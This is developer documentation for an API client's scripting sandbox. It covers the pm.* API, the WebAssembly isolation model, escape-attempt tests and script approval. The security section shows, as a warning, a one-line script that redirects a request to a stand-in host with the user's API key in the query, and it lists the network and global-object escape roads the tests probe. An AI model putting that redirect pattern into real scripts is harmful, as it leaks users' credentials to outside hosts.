# Scripts and assertions

Wayfarer lets you attach a pre-request script, a post-response script, and
a set of visual test assertions to any request. This document describes the
`pm.*` API surface those scripts see and, separately, the isolation model,
verified against `packages/core/src/scripting/` and
`src/app/shared/scripts/` at the time of writing.

> **This document is spot-checked against source, the same way
> [`docs/secrets.md`](secrets.md) is.** If the sandbox implementation
> changes, this file needs to be re-verified line by line against
> `packages/core/src/scripting/` before it's trusted again.

## The `pm.*` API surface

Scripts run with Postman's `pm` object, the globals of Postman's older
sandbox, a `console`, `atob`, `btoa`, `setTimeout` and `require`. The surface is written in
`packages/core/src/scripting/vm-bootstrap.ts` (the code that runs inside
the engine) and `host.ts` beside it (what that code can call). Every part
of it is a row of the compatibility matrix
(`packages/core/test/pm-compat/cases.ts`), with a script that proves the
row; the rows run in Node and in the app's worker.
[`postman-compatibility.md`](postman-compatibility.md) is that matrix as a
table, row by row, and is generated from it. This section says what is
there and where it differs from Postman.

### Variables

| Object | Scope | Stored |
|---|---|---|
| `pm.environment` | the active environment | yes |
| `pm.collectionVariables` | the collection of the saved request | yes |
| `pm.globals` | the global variables | yes |
| `pm.variables` | every scope, nearest first: what `pm.variables.set` set in this run, then environment, the request's folders (the nearest first), collection, globals. Postman has no folder variables, and no object of `pm` writes one | `set` lasts for the run only |
| `pm.iterationData` | the row of a run's data file for this iteration (see "Collection runs") | no; empty in a single send |

Each has `get(name)`, `has(name)`, `toObject()` and `replaceIn(text)`; the
three stored scopes also have `set(name, value)`, `unset(name)` and
`clear()`, and `pm.environment.name` is the environment's name.

- `get` of a name that has no value is `undefined`.
- **A value keeps its type.** `set("n", 5)` is read back as `5`, by this
  script, by the next one and in a later send, and so are a boolean,
  `null`, an object and a list. `undefined`, a function and `NaN` are read
  back as `null`. The value is stored as its JSON with a mark that says so;
  the Variables editor shows that text, and a value you edit there is text
  again. Where a request holds `{{n}}` the value is put in as its text:
  `5`, `false`, `null`, and an object as its JSON, where Postman writes
  `[object Object]`.
- `postman.setEnvironmentVariable` and `postman.setGlobalVariable` do as
  Postman's: a value becomes text unless it is falsy, so `1` is read back
  as `"1"` and `0` as `0`.
- `replaceIn` replaces `{{names}}` from every scope, nearest first, on any
  of the objects, and the dynamic variables (`{{$guid}}` and the rest). A
  name without a value stays as written.
- A protected variable's value is its `{{$secret.…}}` reference, never the
  secret.
- **`set` on a protected variable writes into the vault.** The new value is
  encrypted into the same secret, the variable keeps its reference, and the
  value is stored nowhere as text: a script that refreshes a token can keep
  it protected. In the same run the script reads back what it set. With the
  vault locked the change is refused, with a line in the console, and you
  are not asked for the passphrase in the middle of a script; the same when
  the secret is no longer in the vault. `unset` removes the variable; the
  secret stays in the vault until you delete it there. Whatever happens, a
  script's value is never stored in place of a protected variable's
  reference: the stored rows are checked when the change is written.
- The app stores the changes when the script has ended, each scope in one
  transaction on the stored rows. A change with nowhere to go (no active
  environment, a request in no collection) is said in the console.

### `pm.request`

In a pre-request script: the request being sent, as composed.
`{{variables}}` are not replaced, and the header the Auth tab adds is not
there yet.

In a post-response script: the request as it was sent. Variables are
replaced, the Auth tab's header is among the headers, and the address is the
one the request went to. A vault secret in it reads `***`, and so does an OAuth 2.0 token the app fetched for the send: a script is not
handed a secret, here as in a variable's value. A credential that is not in
the vault (a token typed into the Auth tab or kept in a plain variable) is
shown as it is.

- `pm.request.method`, `pm.request.url` (`toString()`, `getHost()`,
  `getPath()`, `getQueryString()`), `pm.request.headers` (`get`, `has`,
  `add({ key, value })`, `upsert`, `remove`, `toObject`, `each`, `all`,
  `count`), `pm.request.body` (`mode`, `raw`, `urlencoded`, `toString()`,
  `update()`), `pm.request.name`, `pm.request.id`.
- **A pre-request script may change it**, and what it leaves is what is
  sent: assign `method`, `url` or `body.raw`, or use the header list. The
  request you composed, and what is saved, do not change.
- Only a text body and form fields can be read and changed. Of a multipart
  form or a file a script sees `mode` and nothing else.

### `pm.response` (post-response scripts only)

`pm.response` is `null` in a pre-request script.

`code`, `status`, `headers` (`get`, `has`, `toObject`, `each`), `text()`,
`json()` (it throws when the body is not JSON), `responseTime`,
`responseSize`, and the assertions `pm.response.to.have.status(code or
text)`, `.header(name, value?)`, `.body(text or RegExp?)`, `.jsonBody(value?)`
and `pm.response.to.be.ok`, `.success`, `.error`, `.clientError`,
`.serverError`, each also after `.not`. `jsonBody(path, value)` is not
supported.

### `pm.test(label, fn)`, `pm.expect`

`pm.test` runs `fn` at once and records a passed or a failed test. A
function that returns a promise is waited for. `pm.test.skip(label)` runs
nothing and lists the test as skipped, counted neither passed nor failed,
as Newman counts it. Results appear in the
**Tests** tab beside the assertion builder's rows.

`pm.expect` is Chai's `expect` (Chai 6), with Postman's additions for a
response: `pm.expect(pm.response).to.have.status(200)`, `.header`, `.body`,
`.jsonBody`, `.to.be.ok` and the rest. Chai is fetched the first time a
script says `expect`.

A script that ends in an error (it throws, has a syntax error, or is
stopped by a limit) adds one failed row named "Pre-request script" or
"Post-response script" with the error as its message.

**A pre-request script that ends in an error stops the send**, as in
Postman: the request is not built and nothing goes out. The Tests tab opens
with the rows of the tests that ran before the error, the failed row and
the console. Variables the script set before the error are stored. A
`pm.test` that fails is not an error: the request is sent.

### How long each part took

When a script ran, the Tests tab has one line under the results:
`Pre-request script 12 ms · Request 340 ms · Post-response script 8 ms`.
The request's time is the request alone, and is the number the status bar,
`pm.response.responseTime` and history show: a script that waits does not
add to it. A script's time is the time from when it was handed to the
sandbox until its result came back, so the first script of a session also
counts the download of the engine, and a script that calls `pm.sendRequest`
counts those requests.

### `pm.sendRequest(request, callback?)`

Makes a request from a script. With a callback it is called as
`(error, response)`; without one a promise is returned. `request` is an
address or an object with `url`, `method`, `header` (an object, or a list
of `{ key, value }`) and `body` (`{ mode: "raw", raw }`, `{ mode:
"urlencoded", urlencoded: [...] }` or text). `{{variables}}` in it are
replaced. The response has what `pm.response` has.

- **The script does not make the request: it asks the app.** The engine has
  no network. The request goes out as your own does: by the same route
  (from this page, or the Local Bridge), with no cookies, no cache and no
  `Referer`, under your request timeout, and it ends when you cancel.
- **`pm.sendRequest` does not read the vault.** A request that holds a
  `{{$secret.…}}` reference is refused with `WayfarerUnsupportedError` and
  nothing is sent: the reference must never go out as text.
  This is not a wall between a script and your secrets; see "What approving
  a script means" below.
- A script may make 10 requests in one run; the next is answered with an
  error.
- The console gets one line per request: `[pm.sendRequest] GET <address> →
  200`, masked like everything else a script writes.
- The time a request takes does not count against the script's 5 seconds.
- A multipart, file or GraphQL body is not supported. Nothing of these
  requests is kept in history.

### `pm.info`, `pm.execution`

`pm.info.eventName` (`"prerequest"` or `"test"`), `requestName` and
`requestId` (of the saved request; empty for one that is not saved),
`iteration` and `iterationCount` (in a single send 0 and 1; in a run the
iteration from 0, and how many there are).
`pm.execution.setNextRequest(name)` and `pm.execution.skipRequest()` move a
collection run (see "Collection runs"). In a single send they are recorded
and have no effect.

### What is not there

`pm.cookies`, `pm.visualizer`, `pm.vault` and `pm.require` exist so that a
script that calls them is told why: each method throws
`WayfarerUnsupportedError` with the name of what was called.
`clearTimeout`, `setInterval` and `clearInterval` do not exist.
The app's cookie jar (requests through the Local Bridge) is not given to a
script: a cookie's value is a credential. A script reads a response's
`Set-Cookie` headers like its other headers.

### Postman's older sandbox

Scripts written before `pm` existed run as they are:

- `postman.setEnvironmentVariable`, `getEnvironmentVariable`,
  `clearEnvironmentVariable`, `clearEnvironmentVariables`, the same four for
  `GlobalVariable`, `postman.setNextRequest` (recorded, as
  `pm.execution.setNextRequest`) and `postman.getResponseHeader(name)`.
- `tests["name"] = value`: when the script has ended, each name is a test
  that passed if the value is truthy.
- `responseBody` (text), `responseCode` (`code`, `name`, `detail`),
  `responseTime`, `responseHeaders`; they are `undefined` in a pre-request
  script.
- `request` (`method`, `url`, `headers`, `data`, `name`, `id`),
  `environment` and `globals` (copies, as they were when the script
  started), `iteration` (0) and `data` (the row of a run's data file, as
  `pm.iterationData.toObject()`; empty in a single send).

The library globals of that sandbox (`_`, `CryptoJS`, `tv4`, `cheerio`,
`xml2Json`) are not there; use `require` for the ones that ship.

**How this is tested.** A collection of ten requests that use only this
syntax (`packages/core/test/fixtures/postman-legacy.postman_collection.json`)
was run by Newman, Postman's own runner, against the local echo server;
the names and results of its 30 tests are the golden file beside it. A
test runs the same collection through Wayfarer's engine against the same
server and compares. `npm run golden` writes the golden file again; Newman
is fetched for that run and is not a dependency of the app.

### `console`

`console.log`, `console.info`, `console.warn` (prefixed `[warn]`), and
`console.error` (prefixed `[error]`) write lines: text as it is, anything
else as JSON. The **Tests** tab shows them under "Console", the pre-request
script's lines first. 1,000 lines and 1 MB are kept; more is dropped, and
the last line says `[console output truncated]`.

### `atob`, `btoa`, `setTimeout`

`atob(text)` and `btoa(text)` are the browser's. `setTimeout(fn, ms, ...args)`
runs `fn` later, inside the same run: the run ends when no timer, no
request and no promise reaction is left, or at the time limit. A timer
that would fall due after the limit is not waited for.

### `require(name)`

Five libraries ship with the app and can be required by name, as in
Postman's sandbox:

| Name | Library |
|---|---|
| `chai` | Chai 6 (`require("chai").expect`, `.assert`) |
| `crypto-js` | CryptoJS 4.2.0, its last release |
| `lodash` | Lodash 4 |
| `moment` | Moment 2, without locales |
| `uuid` | uuid 14 (`v4()`, `v7()`, `validate()` and the rest) |

`require("atob")` and `require("btoa")` give the two functions. Any other
name throws `WayfarerUnsupportedError: require('xml2js') is not supported`.

A library is JavaScript text that the engine runs, like your script: it has
the same global object and can reach nothing your script cannot. Each is a
file of its own, fetched from the app's origin the first time a script
names it and kept for offline use. A library is found by its name written
in the script: `require("lod" + "ash")` is refused with a message that says
to write the name out.

In `crypto-js`, `MD5`, `SHA1`, `SHA256`, `HmacSHA1`, `HmacSHA256` and
`enc.Utf8`, `enc.Hex` and `enc.Base64` are computed by the app
(`@noble/hashes`), not by the engine, which is an interpreter; they return
what crypto-js returns. The rest of crypto-js (AES, the other hashes, the
incremental `algo.*` API) is its own code, run by the engine. Random bytes
(`uuid.v4()`, `CryptoJS.lib.WordArray.random`, the salt of a passphrase)
come from the browser's `crypto.getRandomValues`.

All five loaded take about 2 MB of the 64 MB a script may hold.

## Visual Test Assertions (Tests tab)

Alongside scripts, requests can carry a list of declarative assertions
(`TestAssertion`), evaluated by `runAssertions`
(`packages/core/src/send/assertions.ts`) without running any user script at all:

- **Targets:** `status` (status code), `duration` (response time in ms),
  `header` (by name, case-insensitive), `body` (whole body, or a dot/bracket
  path like `data.users[0].id`).
- **Operators:** `equals`, `not-equals`, `contains`, `not-contains`,
  `exists`, `not-exists`, `is-array`, `is-object`, `less-than`,
  `greater-than`.

These are pure data evaluated in TypeScript, with no `pm` API and no dynamic
code execution, so they carry none of the isolation considerations below and
are the safer option when a script isn't strictly needed.

## Isolation model

A script is run by **QuickJS**, a JavaScript engine compiled to WebAssembly
(`quickjs-emscripten`), inside a dedicated Web Worker
(`src/app/shared/scripts/quickjs.worker.ts`). The browser never evaluates
the script's text: no `eval`, no `new Function`. That is why scripts run
under the site's Content-Security-Policy, which allows WebAssembly to be
compiled (`'wasm-unsafe-eval'`) and still forbids `eval` and inline script.

**The sandbox is an allow-list.** The engine has its own global object. It
starts with what the JavaScript language defines (`Object`, `JSON`,
`Promise`, `Math` and so on) and nothing a browser adds: no `fetch`, no
`XMLHttpRequest`, no `WebSocket`, no `self`, no `postMessage`, no
`importScripts`, no storage, no module loader. `runScript`
(`packages/core/src/scripting/host.ts`) then adds exactly seventeen names:
`pm`, `console`, `atob`, `btoa`, `setTimeout`, `require`, and the eleven of
Postman's older sandbox (`postman`, `tests`, `responseBody`, `responseCode`,
`responseTime`, `responseHeaders`, `request`, `environment`, `globals`,
`iteration`, `data`). A new browser API
cannot appear inside the engine, because the engine is not the browser.
`require` loads nothing from anywhere: it evaluates, inside the engine, one
of five libraries the app was built with.

**How this is tested.** `e2e/sandbox-escape.spec.ts` runs
escape attempts from inside a script, in Chromium, Firefox and WebKit, on
the production build with the production headers:

- 35 names a browser, a worker or Node would offer (`fetch`,
  `XMLHttpRequest`, `WebSocket`, `importScripts`, `postMessage`, `self`,
  `indexedDB`, `WebAssembly`, `EventTarget` and the rest) are looked up by eight
  roads to the global object: a plain `typeof`, indirect `eval`,
  `globalThis`, `Function('return this')()`, an object's
  `constructor.constructor`, the constructor of a host function, of an async
  function and of a generator. Each must find nothing.
- The global object is the engine's own by every road, `globalThis.constructor`
  is the engine's `Object`, and its own property names are exactly the
  language's list plus the seventeen.
- Ten network roads are called with a variable's value in the address
  (`fetch`, `XMLHttpRequest`, `WebSocket`, `EventSource`, `sendBeacon`,
  `importScripts`, `Image`, `Worker`, `require` of a module of Node, a
  string given to `setTimeout`), and a dynamic `import()` of an `https:` and
  a `data:` address. With all five libraries loaded the same names are
  looked up again, also through Lodash's own `get` and `template`. From outside, the test counts every request the browser made: the
  only one that left the app's origin is the user's own request.
- A forged result cannot be posted: there is no `postMessage` and no worker
  scope to post from.
- A script that changes `Object.prototype`, `JSON` and `Array.prototype`
  finds them whole on the next run, and the page's own are untouched.
- **The one exception to "a script makes no request"** is `pm.sendRequest`,
  and the suite pins it down: a script asks for seven requests, three more
  that hold a vault secret's reference, and an eleventh call. From outside,
  the requests that left the app's origin are exactly the seven and the
  user's own; the three were refused by name, and each request that went
  out carries no cookie and no `Referer`.
- 0 Content-Security-Policy and Trusted Types violation events throughout.

`packages/core/src/scripting/host.spec.ts` asserts the same list of global
names in Node, and that a host function refuses any argument that is not
the type it takes.

**What crosses the boundary.** The functions behind `pm`, `console` and the
rest take and return strings, numbers and booleans only, and check the type
of each argument themselves. No object of the app, the worker or the page is
ever handed to a script. The response is given to the script as JSON text
and parsed inside the engine.

**What a script is given.** The enabled variables of the active
environment, of the request's collection and the globals, by name; for a
pre-request script the request as composed; and for a post-response script
the request as it was sent, with every vault secret in it masked, and the
response. A protected variable's value is its `{{$secret.…}}` reference,
not the secret. A script cannot make a request itself: `pm.sendRequest` asks the
app to make one (see above), and the app refuses one that holds a secret's
reference.

**What a script writes is masked.** Console lines, test names and messages,
and a script's own error pass through the same redactor as history
(`Redactor`, `@wayfarer/core`) before they are shown: a vault secret or a
credential of the request reads `***`, also when the server sent it back
and the script read it from the response. A variable a post-response script
sets is stored, in whichever scope, so a vault secret in its value is masked too; a credential
that is not a vault secret is kept as it is, since it came from your
environment. `e2e/secrets-wire.spec.ts` runs a script that writes an echoed
secret to every one of these places and finds it in none.

**Limits.** Each run gets a new engine runtime, so no script sees another's
state. A run is stopped after 5 seconds ("Script timed out after 5000 ms"),
when the engine holds more than 64 MB ("Script exceeded memory limit (64 MB)":
the engine is loaded with a WebAssembly memory that cannot grow past that,
since QuickJS's own memory limit does not count what a script allocates in
this build), and
when it recurses too deep ("Script exceeded the stack limit": between
about 700 and 1,500 calls, depending on the browser). A script cannot catch
the time limit. After any of the three the worker is
ended and the next run starts a new one. The page also stops waiting one
second after the time limit, should the engine itself not answer. A script
that writes more than 1 MB of test results and variables is ended with
"Script wrote too many test results and variables."

**Loading.** The engine (about 500 kB of WebAssembly) and its worker are
fetched the first time a script runs, from the app's own origin, and kept
by the service worker after that, so scripts run offline. A library (11 to
75 kB each) is fetched the first time a script requires it, and kept the
same way.

## What approving a script means

A script you run is trusted with the request it runs beside. It is never
handed a vault secret's value in a pre-request script, and `pm.sendRequest`
never reads the vault. But a pre-request script can change the request you
are about to send (`pm.request`), and it can set the variables that
request is built from: the address, a header, the body. The app then
builds that request as it builds any other, vault secrets included, and
sends it where it now points. A script that writes
`pm.request.url = "https://elsewhere.example/?k=" + pm.environment.get("API_KEY")`
sends your key elsewhere.

This is the reason a script that came from a file, a backup or history
does not run until you have read it (the section after next), and the
reason to read it. Nothing in the app can tell a script that signs a
request from one that redirects it.

A post-response script sees the request as it was sent with its vault
secrets masked, but it reads the response as it came: a server that sends a
secret back gives it to the script.

## When a script sends a request with a secret to another host

One case the app does catch, and asks about. When a request
is sent, the app works out the host it would go to twice: as you composed
it with the variables as they were, and as its pre-request script left it,
with the variables as they are now. If the two differ and the request uses
a vault secret or an OAuth 2.0 token, a dialog names both hosts before the
vault is read or the token fetched:

- **Send to {host}** sends the request where the script pointed it.
- **Do not send** sends nothing, and puts back every variable that script
  set, and the old value of a vault secret it replaced, so that pressing
  Send again asks again.

"Host" is the name and the port. A script that changes the scheme, the
path, the query or a header on the same host is not asked about.

**What this does not catch.** It compares one send. A variable that a
script set in an earlier send is, by the next send, simply the variable's
value: if a post-response script, or the pre-request script of a request
without a secret, stores another host in a variable, the next request built
from that variable goes there with its secrets and no question. The
variable chips under the address show the value a request will be sent
with. The review of a script before it runs remains the control; this
dialog is a second look at the most direct case, not a wall.

**In a collection run** the comparison is wider, since a run is where a
script of one request sets the host of the next. When the run starts, the
app keeps the variables as they are. Each request's host is worked out
under those, with the row of the data file, and again as the request is
built. If the two differ and the request uses a vault secret or an OAuth 2.0 token, the run
pauses with the same question, naming the request. **Send to {host} for
this run** says what it allows: every later request of the run may go to
that host without asking. **Do not send** sends nothing and ends the run. A request with neither is
not asked about, and a host that came from the data file is not a change.
The next run starts from the variables as they are by then: what an earlier
run stored is that run's baseline.

## Collection runs

**Run…** in the menu of a collection or of a folder opens a tab for a run
of its requests, in the order of the list, which is the order of a Postman
file and of Newman: a folder's folders and requests are one list, and a
request that stands before a folder is sent before the requests of that
folder. Nothing is sent until **Run**.

- **Each request is sent as Send would send it**: its pre-request scripts
  from the collection inward, the request built with the variables they
  left, its post-response scripts, its assertions; the trust gate, the
  vault and the secret check of a send. A request whose scripts wait for a
  review is sent without them, and the run says so. A request that cannot
  be sent (no address, a variable without a value) is a failed result, and
  the run goes on.
- **Iterations** run the requests again from the first. What one iteration
  stored in a variable is there for the next.
- **A data file** gives each iteration a row: CSV (RFC 4180) with the
  names in its first line, or a JSON list of objects; 10 MB at most. A row's
  values are `pm.iterationData`, and they win over the environment's in
  `pm.variables` and in `{{…}}`. A JSON value that is not text keeps its
  type; a CSV value is text. With no number of iterations the run goes once
  for each row; with fewer the rest are not used, and with more the last
  row is used again. The file is read into the page and is not stored.
- **`pm.execution.setNextRequest(name)`** names the request that follows,
  by name or by id, the last of that name when several have it. `null`, or
  a name no request of the run has, ends the iteration, not the run. The
  last call of a request's scripts counts. **`pm.execution.skipRequest()`**
  in a pre-request script holds the request back: it is listed as skipped.
  Each of these was asked of Newman 6.2.3, and two collections run by
  Newman hold the engine to it (`packages/core/test/run`).
- **Stop on the first failure** ends the run at a failed test, or at a
  request that got no response. A status such as 500 with no test about it
  is a response.
- **Stop run** stops within one request: the one on its way is
  stopped, and no other is sent. Nothing but Stop run ends a run whose
  scripts send it in a circle.
- **A run is not history.** Its requests are not written there, and a
  run's tab is not stored: a reload does not bring it back. You may open
  another tab while a run goes on.
- **Reports**, once a run has ended: JSON (`"$id": "wayfarer/run"`),
  JUnit XML as CI servers read it (validated against Jenkins' JUnit schema
  in the tests), and a HAR 1.2 file of every exchange, masked as history
  is: a vault secret and a credential read `***`.

The order differs from Postman's in one case: a Postman file may hold a
request before a folder, and Newman runs them in the file's order. Here a
folder's folders come before its requests, as the list shows them.

## Scripts of a collection and of a folder

A collection and a folder have scripts of their own (right-click,
**Collection settings…** or **Folder settings…**, then **Scripts** in the tab
that opens). They run for every request in them:

1. the collection's pre-request script,
2. each folder's, from the outermost folder to the one the request is in,
3. the request's own;

then the request is built and sent, and the post-response scripts run in
the same order. Each script is a run of its own, under the limits above,
and is given the variables as the one before it left them, and `pm.request`
as the one before it left it. `pm.info.eventName` says which kind it is;
`pm.info.requestName` names the request being sent.

A pre-request script that ends in an error stops the send, whichever of them
it is: no later script runs and nothing is sent. The Tests tab names it by
its kind and where it is from (a folder's, the collection's or the
request's own). A post-response script that ends in an
error is a failed row, and the ones after it still run.

The question about another host (above) compares the request before the
first of these scripts with the request after the last, so a collection's
script that moves a request is asked about like the request's own. On
"Do not send", what every one of them set is put back.

## Which scripts may run

A script you type runs. A script that came from somewhere else waits for
you (plan decision D6):

- **A collection made in this app is trusted.** When you save a request
  into it, or save its settings or a folder's, the SHA-256 of each script
  saved is added to the collection's list of approved scripts.
- **An imported collection, and one restored from a backup, is not
  trusted.** Its requests are sent without their scripts; assertions still
  run. The Scripts tab says so and offers **Review scripts**: a dialog with
  every script of the collection, read-only: its own, its folders' and its requests'. All of each script's code is on
  the page, with line numbers, so the dialog scrolls and not a box in it; a line that names `sendRequest` is marked
  "sends a request" and listed above the code. <!-- claim:C-109 --> A call whose name the script builds when it runs
  (`pm["send" + "Request"]`) is not found by that mark: read the code. "Trust these scripts" marks
  the collection trusted and stores the digest of each script shown. The
  same review is offered where you meet the scripts first: the import's
  report (**Import and review scripts…**, which imports the collection
  untrusted and then opens the review) and a run of the collection
  (**Review scripts…**). Each opens this one dialog, and nothing else
  approves.
- **A request's scripts run only if all of them may.** The request's own
  and those of its collection and its folders are checked together: one
  that is not approved holds the others back, since each works on what the
  one before it did.
- **A script runs only if its own digest is in its collection's list.**
  Importing the same collection again makes it untrusted again. A script
  that reached storage any other way is not in the list and does not run.
- **Saving does not approve what you have not reviewed.** A script that was
  waiting stays unapproved when you save it, also into another collection.
  The same holds for a collection's and a folder's settings, which are
  written as you edit them: each write asks whether the scripts stored
  before it were allowed to run, so editing a script that waits for review
  never approves it, and editing one that runs keeps it running.
- **A history entry** carries the scripts of the request as it was sent.
  Opened from history they wait for a review of their own, which lasts
  while that entry is in the composer.
- **A tab that a reload brought back** keeps what it had. Stored with each
  tab are the SHA-256 digests of the scripts in it that were allowed to run
  at that moment: ones you typed, or ones approved in the tab's collection.
  After a reload a script runs only if its digest is in that list. Any other
  text waits for a review of its own ("This tab, as it was stored"), as a
  history entry's does. Scripts the tab did not change are its saved
  request's, and the collection's list decides about those as before. The
  list is in the same database as a collection's list of approved scripts
  and is worth what that is: it tells a script you had here from one that
  got into the stored tab some other way, not from one put there by
  something that can write the whole database.
- **A duplicate of a tab** stands where its original stands: the same saved
  request, the same scripts waiting.

The check is made on the stored text the composer was loaded from, when you
press Send (`src/app/services/script-trust.ts`). What you then type into the
composer is your own.

See [SECURITY.md](../SECURITY.md) for how to report a concern.
